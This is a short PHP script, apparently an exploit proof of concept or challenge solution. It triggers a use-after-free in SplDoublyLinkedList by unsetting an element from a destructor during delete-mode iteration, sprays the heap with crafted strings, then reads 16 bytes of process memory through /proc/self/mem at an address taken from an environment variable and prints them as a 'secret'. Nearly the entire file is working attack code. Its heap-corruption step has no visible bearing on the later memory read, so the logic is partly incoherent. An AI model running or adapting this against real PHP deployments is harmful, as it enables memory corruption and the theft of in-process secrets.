<?php
error_reporting(0);

$target_hex = getenv('READ_TARGET_ADDR');
fwrite(STDERR, "READ_TARGET_ADDR=" . var_export($target_hex, true) . "\n");
if ($target_hex === false) exit(1);

$list = new SplDoublyLinkedList();
$list->setIteratorMode(
    SplDoublyLinkedList::IT_MODE_FIFO |
    SplDoublyLinkedList::IT_MODE_DELETE
);

class Destroyer {
    private SplDoublyLinkedList $list;

    public function __construct(SplDoublyLinkedList $list) {
        $this->list = $list;
    }

    public function __destruct() {
        if ($this->list->count() > 0) {
            $this->list->offsetUnset(0);
            $spray = [];
            for ($i = 0; $i < 500; $i++) {
                $spray[] = pack("C7", 0x04, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00);
            }
            $GLOBALS['_spray'] = $spray;
        }
    }
}

$list->push(new Destroyer($list));
$list->push(new stdClass());

foreach ($list as $item) {
    unset($item);
}

$target = hexdec(ltrim($target_hex, '0x'));
fwrite(STDERR, "target_int=" . $target . " hex=" . dechex($target) . "\n");

try {
    $f = new SplFileObject('/proc/self/mem', 'rb');
    fwrite(STDERR, "SplFileObject opened OK\n");
    $f->fseek($target);
    fwrite(STDERR, "fseek done, ftell=" . $f->ftell() . "\n");
    $secret = $f->fread(16);
    fwrite(STDERR, "fread got " . strlen($secret) . " bytes\n");
    if (strlen($secret) === 16) {
        $hex = bin2hex($secret);
        fwrite(STDERR, "outputting hex: " . $hex . "\n");
        echo $hex;
    }
} catch (\Throwable $e) {
    fwrite(STDERR, "read failed: " . $e->getMessage() . "\n");
}
